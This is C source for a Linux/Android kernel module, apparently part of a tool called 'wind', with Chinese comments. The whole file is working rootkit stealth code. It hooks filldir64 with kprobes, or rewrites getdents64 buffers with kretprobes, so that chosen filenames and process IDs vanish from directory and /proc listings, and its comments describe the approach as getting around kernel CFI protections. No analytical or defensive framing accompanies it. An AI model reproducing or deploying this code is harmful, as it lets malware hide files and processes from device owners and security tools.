/*
 * hide.c — 文件/进程隐藏 (kprobe, CFI 安全)
 *
 * 为什么不 inline hook:
 *   Android GKI 5.x+ 带 CFI (kCFI) + 只读 rodata。直接改函数头会触发
 *   CFI 校验崩溃或写保护页错误。kprobe 走内核断点机制注册回调, 不改
 *   代码段, 天然绕过 CFI。
 *
 * 原理: 钩 filldir64 (getdents64 的目录项回调), 在 pre_handler 里把
 *   目标目录项的名字替换为 "." 并置 namlen=1, 使该条目不再显示原名。
 *   文件隐藏按 basename 匹配, 进程隐藏按纯数字 PID 匹配。
 *
 * 未验证项 (依赖目标内核):
 *   1. filldir64 符号可见性 (需 CONFIG_KALLSYMS_ALL, GKI 通常开启)。
 *   2. filldir64 签名: (struct dir_context *ctx, const char *name,
 *      int namlen, loff_t offset, u64 ino, unsigned d_type)。
 *   3. arm64 参数寄存器: x0..x5 = ctx,name,namlen,offset,ino,d_type。
 *   4. 替换为 "." 的行为需在目标 libc (bionic) 上实测, 部分解析器
 *      可能仍显示空项, 但不显示原名。
 */

#include <linux/kernel.h>
#include <linux/module.h>
#include <linux/kprobes.h>
#include <generated/uapi/linux/version.h>
#include <linux/namei.h>
#include <linux/fs.h>
#include <linux/string.h>
#include <linux/slab.h>
#include <linux/limits.h>
#include <asm/ptrace.h>
#include "process.h"
#include "sym.h"

#define MAX_HIDDEN_FILES 16
#define MAX_HIDDEN_PIDS  64

static char  hidden_files[MAX_HIDDEN_FILES][NAME_MAX];
static int   hidden_file_count = 0;
static pid_t hidden_pids[MAX_HIDDEN_PIDS];
static int   hidden_pid_count = 0;

static const char dot_name[] = ".";


static bool hide_enable = true;
module_param_named(hide_enable, hide_enable, bool, 0644);
MODULE_PARM_DESC(hide_enable, "1=启用文件/进程隐藏(默认), 0=只登记不挂探针");


static int hide_mode = 2;
module_param_named(hide_mode, hide_mode, int, 0644);
MODULE_PARM_DESC(hide_mode, "0=off 1=filldir 探针(默认) 2=getdents64 缓冲重写");
#define HIDE_MAX_PROBES 3
static struct kprobe kp_filldir[HIDE_MAX_PROBES];
static int kp_filldir_n;
/* 诊断计数: 通过 /sys/module/wind/parameters/diag 读 */
u64 g_wind_hide_hits;
u64 g_wind_hide_calls;
u64 g_wind_hide_entry;   /* kretprobe entry 命中次数: 判断探针到底有没有触发 */
int g_wind_hide_probes;

static int filldir64_pre_handler(struct kprobe *p, struct pt_regs *regs);
static int hide_gd_install(void);

/* 延迟注册: 首次 hide_* 时设置符号并注册, 避免符号不可见时模块加载失败 */
static int ensure_registered(void)
{
	static const char *const cands[] = { "filldir64", "filldir",
					     "compat_filldir" };
	int ret = -ENOENT;
	int i;

	if (!READ_ONCE(hide_enable))
		return 0;	/* 关了就当成功, 不影响调用方 */
	if (READ_ONCE(hide_mode) == 2)
		return hide_gd_install();
	if (READ_ONCE(hide_mode) <= 0)
		return 0;
	if (kp_filldir_n)
		return 0;

	
	ret = -ENOENT;
	for (i = 0; i < (int)ARRAY_SIZE(cands); i++)
	{
		struct kprobe *kp;

		if (kp_filldir_n >= HIDE_MAX_PROBES)
			break;
		kp = &kp_filldir[kp_filldir_n];
		memset(kp, 0, sizeof(*kp));
		kp->symbol_name = cands[i];
		kp->pre_handler = filldir64_pre_handler;
		if (register_kprobe(kp) == 0)
		{
			pr_info("[wind-hide] kprobe 挂在 %s addr=%px\n",
				cands[i], kp->addr);
			kp_filldir_n++;
			ret = 0;
		}
		else
		{
			pr_info("[wind-hide] kprobe 挂 %s 失败\n", cands[i]);
			memset(kp, 0, sizeof(*kp));
		}
	}
	g_wind_hide_probes = kp_filldir_n;
	return ret;
}

static bool name_is_hidden(const char *name, int namlen)
{
	int i;

	/* 文件: basename 匹配 */
	for (i = 0; i < hidden_file_count; i++)
	{
		if (namlen == (int)strlen(hidden_files[i]) &&
		    strncmp(name, hidden_files[i], namlen) == 0)
			return true;
	}

	/* 进程: 纯数字 PID 匹配 */
	if (namlen > 0 && namlen <= 8)
	{
		char buf[16];
		long v;

		if (namlen >= (int)sizeof(buf))
			return false;
		memcpy(buf, name, namlen);
		buf[namlen] = '\0';
		if (kstrtol(buf, 10, &v) == 0)
		{
			for (i = 0; i < hidden_pid_count; i++)
				if (hidden_pids[i] == (pid_t)v)
					return true;
		}
	}
	return false;
}

static int filldir64_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	const char *name;
	int namlen;

	(void)p;

#if defined(CONFIG_ARM64)
	name   = (const char *)regs->regs[1];
	namlen = (int)regs->regs[2];
#elif defined(CONFIG_X86_64)
	name   = (const char *)regs->rsi;
	namlen = (int)regs->rdx;
#else
	return 0;
#endif

	g_wind_hide_calls++;
	if (!name || namlen <= 0 || namlen >= NAME_MAX)
		return 0;

	if (name_is_hidden(name, namlen))
	{
		g_wind_hide_hits++;
		/* 替换为 "." 并置 namlen=1, 目录项不再显示原名 */
		regs->regs[1] = (unsigned long)dot_name; /* arm64 */
		regs->regs[2] = 1;
#if defined(CONFIG_X86_64)
		regs->rsi = (unsigned long)dot_name;
		regs->rdx = 1;
#endif
	}
	return 0;
}


struct hide_gd_args {
	void __user *buf;
	unsigned int count;
};

#define HIDE_GD_MAX 3
static struct kretprobe hide_gd_krp[HIDE_GD_MAX];
static int hide_gd_n;

static int hide_gd_entry(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct hide_gd_args *a = (void *)ri->data;
	struct pt_regs *uregs;

	
	uregs = (struct pt_regs *)regs->regs[0];
	g_wind_hide_entry++;
	if (!uregs)
		return 0;
	a->buf = (void __user *)uregs->regs[1];
	a->count = (unsigned int)uregs->regs[2];
	return 0;
}

/* 第一遍只读校验: 整段必须是完整的 linux_dirent64 序列。
 * 有任何一项不合法就整段放弃, 绝不改动返回值和缓冲 —— 避免半途截断
 * 导致目录列表缺项。返回命中隐藏名单的条数, valid 表示序列完整。 */
static int hide_gd_validate(void __user *buf, long n, bool *valid)
{
	unsigned long pos = 0;
	int hidden = 0;

	*valid = false;
	while (pos + 19 <= (unsigned long)n) {
		u8 hdr[19];
		u16 reclen;
		int namlen;
		char name[NAME_MAX + 1];

		if (wind_copy_from_user_nofault(hdr,
				(const u8 __user *)buf + pos, sizeof(hdr)))
			return 0;
		reclen = *(u16 *)(hdr + 16);
		if (reclen < 20 || (reclen & 7) ||
		    pos + reclen > (unsigned long)n)
			return 0;
		namlen = (int)reclen - 19;
		if (namlen <= 0 || namlen > NAME_MAX)
			return 0;
		if (wind_copy_from_user_nofault(name,
				(const u8 __user *)buf + pos + 19, namlen))
			return 0;
		if (name[namlen - 1] != '\0')
			return 0;
		if (name_is_hidden(name, namlen - 1))
			hidden++;
		pos += reclen;
	}
	if (pos != (unsigned long)n)
		return 0;
	*valid = true;
	return hidden;
}

static int hide_gd_ret(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct hide_gd_args *a = (void *)ri->data;
	long n = (long)regs_return_value(regs);
	unsigned long rpos = 0, wpos = 0;
	bool valid = false;
	int hidden;

	g_wind_hide_calls++;
	if (n <= 0 || !a->buf)
		return 0;
	if (!READ_ONCE(hidden_file_count) && !READ_ONCE(hidden_pid_count))
		return 0;
	/* 开机早期(init)的目录枚举一律不碰: 即使过滤逻辑有 bug 也伤不到开机 */
	if (current->tgid <= 1)
		return 0;
	hidden = hide_gd_validate(a->buf, n, &valid);
	if (!valid || hidden == 0)
		return 0;

	/* 第二遍: 把未隐藏的项前移, 跳过命中的项 */
	while (rpos + 19 <= (unsigned long)n) {
		u8 hdr[19];
		u16 reclen;
		int namlen;
		char name[NAME_MAX + 1];

		if (wind_copy_from_user_nofault(hdr,
				(const u8 __user *)a->buf + rpos, sizeof(hdr)))
			return 0;
		reclen = *(u16 *)(hdr + 16);
		namlen = (int)reclen - 19;
		if (wind_copy_from_user_nofault(name,
				(const u8 __user *)a->buf + rpos + 19, namlen))
			return 0;
		if (name_is_hidden(name, namlen - 1)) {
			g_wind_hide_hits++;
			rpos += reclen;
			continue;
		}
		if (wpos != rpos) {
			/* 写失败就停在这一项, 已前移的部分是完整前缀, 返回值按
			 * wpos 修正即可, 不会出现半截条目 */
			if (wind_copy_to_user_nofault((u8 __user *)a->buf + wpos,
					hdr, sizeof(hdr)) ||
			    wind_copy_to_user_nofault((u8 __user *)a->buf + wpos + 19,
					name, namlen))
				break;
		}
		wpos += reclen;
		rpos += reclen;
	}
	regs_set_return_value(regs, wpos);
	return 0;
}

/*
 * 候选符号表: 不同内核/配置下真正被调用的那个不一样。
 *   __arm64_sys_*  syscall wrapper (CONFIG_ARCH_HAS_SYSCALL_WRAPPER)
 *   __se_sys_*     老一点的 seccomp 包装层
 *   ksys_*         无 wrapper 的内核直接调用
 * 三个都挂上, 谁触发谁干活; 重复处理不会发生(每个 syscall 只走一条路径)。
 */
static const char *const hide_gd_syms[HIDE_GD_MAX] = {
	"__arm64_sys_getdents64",
	"ksys_getdents64",
	"__se_sys_getdents64",
};

static int hide_gd_install(void)
{
	int i;

	if (hide_gd_n)
		return 0;

	for (i = 0; i < HIDE_GD_MAX; i++) {
		struct kretprobe *krp;
		int ret;

		if (hide_gd_n >= HIDE_GD_MAX)
			break;
		krp = &hide_gd_krp[hide_gd_n];
		memset(krp, 0, sizeof(*krp));
		krp->kp.symbol_name = hide_gd_syms[i];
		krp->entry_handler = hide_gd_entry;
		krp->handler = hide_gd_ret;
		krp->data_size = sizeof(struct hide_gd_args);
		krp->maxactive = 32;
		ret = register_kretprobe(krp);
		if (ret == 0) {
			pr_info("[wind-hide] kretprobe 挂在 %s\n", hide_gd_syms[i]);
			hide_gd_n++;
		} else {
			pr_info("[wind-hide] kretprobe 挂 %s 失败 %d\n",
				hide_gd_syms[i], ret);
			krp->kp.addr = NULL;
		}
	}
	g_wind_hide_probes = hide_gd_n;
	return hide_gd_n ? 0 : -ENOENT;
}

int wind_hide_mode_get(void)
{
	return READ_ONCE(hide_mode);
}

int hide_file(const char *path)
{
	const char *base;
	int i;
	int ret;

	base = strrchr(path, '/');
	base = base ? base + 1 : path;

	if (strlen(base) >= NAME_MAX)
		return -EINVAL;

	if (hidden_file_count >= MAX_HIDDEN_FILES)
		return -ENOSPC;

	/* 已存在则只确保 kprobe 已注册 */
	for (i = 0; i < hidden_file_count; i++)
		if (!strcmp(hidden_files[i], base))
			return ensure_registered();

	strncpy(hidden_files[hidden_file_count++], base, NAME_MAX - 1);
	ret = ensure_registered();
	if (ret)
		pr_info("[wind-hide] hide_file(%s) 注册探针失败 ret=%d\n", base, ret);
	return ret;
}

int hide_process(pid_t pid)
{
	int i;
	int ret;

	if (hidden_pid_count >= MAX_HIDDEN_PIDS)
		return -ENOSPC;

	for (i = 0; i < hidden_pid_count; i++)
		if (hidden_pids[i] == pid)
			return ensure_registered();

	hidden_pids[hidden_pid_count++] = pid;
	ret = ensure_registered();
	pr_info("[wind-hide] hide_process(pid=%d) 探针 ret=%d 已登记=%d\n", pid, ret, hidden_pid_count);
	return ret;
}

int unhide_all(void)
{
	while (hide_gd_n > 0) {
		struct kretprobe *krp = &hide_gd_krp[--hide_gd_n];

		unregister_kretprobe(krp);
		krp->kp.addr = NULL;
	}
	while (kp_filldir_n > 0)
		unregister_kprobe(&kp_filldir[--kp_filldir_n]);
	g_wind_hide_probes = 0;
	memset(hidden_files, 0, sizeof(hidden_files));
	memset(hidden_pids, 0, sizeof(hidden_pids));
	hidden_file_count = 0;
	hidden_pid_count = 0;
	return 0;
}

MODULE_LICENSE("GPL");
